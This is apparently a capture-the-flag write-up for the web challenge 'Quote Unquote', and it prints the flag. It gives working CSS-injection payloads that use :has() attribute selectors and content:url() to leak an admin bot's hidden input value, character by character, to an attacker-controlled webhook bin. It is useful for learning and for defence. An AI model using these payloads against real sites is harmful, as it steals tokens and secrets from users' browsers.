# Quote Unquote
category: Web
board: Web
points: 100
author:
file: none
flag: RAITCTF{quote-QEaTZaKcgZ8RraYqyIdGV82YRtruKCDO8Fg1RzlJZ7S2Bo2MxfgTbVu}

## Description
A guestbook web application served on port 5000, with a report endpoint that sends an organizer bot to visit the page. The flag sits in an admin-only input the bot can see but we cannot.

## Solution
### Overview
The guestbook stores our `message` as raw HTML, and a bot visits the page as an admin whose view holds the flag in an input value. A strict CSP blocks scripts (`script-src 'none'`) but allows inline CSS and any image source (`style-src 'unsafe-inline'; img-src *`). We abuse that with CSS attribute selectors: a `:has()` rule that matches a flag prefix fires a `content:url()` to our webhook bin. Each request that lands tells us the next character. We recover the flag one character at a time, 70 characters in total.

### 1. Set up an exfiltration bin
We create a Webhook.site bin so every request the bot's browser makes to `$BASE/...` is logged. Keep the base URL handy for the CSS payloads.

### 2. Recon the endpoints
`/guestbook` accepts `name` and `message` and inserts the message as raw HTML. `/report` queues the organizer bot and returns `{"status":"queued"}`. The response headers show the CSP that permits inline styles and external images while banning scripts.

### 3. Confirm the bot loads external images
We post a guestbook entry with an `<img>` pointing at `$BASE/PING`, trigger `/report`, then poll the bin. A request to `/PING` confirms the bot visits the guestbook and fetches external images, so a CSS image oracle will work.

### 4. Build the CSS oracle
Each payload opens with a repair prefix that closes any open quote, tag, or style block left by earlier entries, then starts a fresh `<style>`. One rule confirms the oracle is live, another tests a candidate prefix.

```css
'">--></style><style>
body:has([value*="RAIT"])::before{content:url($BASE/alive)!important}
body:has([value^="RAITCTF{q"])::before{content:url($BASE/q)!important}
</style>
```

If `/alive` and `/q` both appear in the bin, the flag starts with `RAITCTF{q`. If only `/alive` fires, the candidate character is wrong and we test the next one.

### 5. Extract character by character
For each position we emit one rule per candidate character, encoding the position and the character's hex into the requested path so a single bot visit tests many candidates at once.

```css
body:has([value^="KNOWN_PREFIXc"])::before{
  content:url($BASE/s<POSITION>_<HEX_OF_c>)!important;
}
```

Because each guestbook message is capped near 1200 characters, we split the candidate rules across several messages, trigger `/report`, and poll after 15 to 20 seconds. The path that comes back names the correct character, which we append to the known prefix. We repeat through the full alphabet, digits, and symbols until the character is `}`.

### 6. Verify the exact flag
A final payload matches the whole recovered string with `[value="..."]`. When the `/exact` path fires, the flag is confirmed character for character.

![The report trigger and the verify run reporting exact_match with the recovered flag. | Confirms the CSS oracle rebuilt the admin-only flag exactly, end to end.](../assets/Web - Quote Unquote/01-flag.jpeg)

### Traps
- Without the repair prefix, a leftover open quote or tag from an earlier entry swallows the payload and no rule fires.
- Webhook.site returns 429 under fast polling; waiting 20 seconds or using a local listener avoids losing results.
